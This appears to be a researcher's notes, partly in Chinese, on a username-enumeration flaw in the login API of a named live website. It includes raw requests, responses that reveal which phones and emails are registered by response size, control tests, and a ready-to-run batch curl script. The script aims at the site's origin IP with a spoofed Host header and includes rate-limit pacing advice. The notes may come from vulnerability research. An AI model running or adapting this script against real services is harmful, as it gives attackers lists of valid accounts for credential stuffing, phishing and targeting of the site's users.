POST /uc/p/oauth/third/before HTTP/1.1
Host: aeget.com
Content-Type: application/x-www-form-urlencoded;charset=UTF-8
platform: web
tenantId: 0
Origin: https://aeget.com
Referer: https://aeget.com/en/login

username=13000000001&telCountryCode=86


=== A. 已注册手机（200 / 206B）===
{"code":0,"msg":"success","data":{"isThirdLogin":false,"code":-10022,
 "msg":"<uuid>#13000000001_4","data":"86#1300****0001","uuid":"<uuid>"}}
要点：无 judgeToken 字段；data 回显掩码号码；msg 票据与登录链 prefixAuth 同构但 _4 后缀。


=== B. 已注册邮箱（200 / 229B）===
{"code":0,"msg":"success","data":{"isThirdLogin":false,"code":-10021,
 "msg":"<uuid>#<email>_4","data":"wi****@gmail.com","uuid":"<uuid>"}}
要点：邮箱同样能判存在，且回显掩码邮箱；无 judgeToken。


=== C. 账号被爆破锁定（200 / 104B）===
{"code":-1,"msg":"Too many incorrect password attempts. Please try logging in again later.","data":null}


=== D. 不存在（200 / 62B）===
{"code":-1,"msg":"Incorrect username or password","data":null}


=== E. 方法/路径对照（排除统一拦截）===
GET  /uc/p/oauth/third/before  -> 405 Method Not Allowed（118B JSON）
POST /uc/p/oauth/third/after   -> 403 Forbidden（108B JSON）
POST /uc/p/oauth/third/login   -> 403 Forbidden
POST /uc/p/oauth/third         -> 403 Forbidden
=> 只有 before 在业务层可达，62/206B 是业务分族而非网关统一响应。


=== F. 阴性对照：票据 ≠ judgeToken（全部 200 / 120B）===
POST /uc/p/login/first   judgeToken=<回包 uuid>
POST /uc/p/login/first   judgeToken=<msg 内票据 uuid>
POST /uc/p/login/first   judgeToken=<uuid>#<username>_4
POST /uc/p/login/first   不带 judgeToken
四种均回：
{"code":-1,"msg":"Verification timeout, click Cancel to fill in the information again on the previous page","data":null}
=> 本接口只提供账号状态 oracle，不能绕 GeeTest。


=== G. 批量脚本 ===
while read -r u; do
  printf '%s\t' "$u"
  curl -sk -m 15 -X POST 'https://47.237.193.252/uc/p/oauth/third/before' \
    -H 'Host: aeget.com' \
    -H 'Content-Type: application/x-www-form-urlencoded;charset=UTF-8' \
    -H 'platform: web' -H 'tenantId: 0' \
    --data "username=${u}&telCountryCode=86" \
    -w '\t%{http_code}\t%{size_download}\n'
  sleep 0.2
done < accounts.txt

awk -F'\t' '$3==206{print "registered_phone",$1}
            $3==229{print "registered_email",$1}
            $3==104{print "locked",$1}
            $3==62 {print "not_found",$1}' accounts.tsv


=== H. 响应头（限流判据）===
x-ratelimit-burst-capacity: 1000
x-ratelimit-replenish-rate: 1000
=> 非限流导致的体积分叉；但批量仍建议保持 ≤5 req/s，429/空响应不作账号结论。
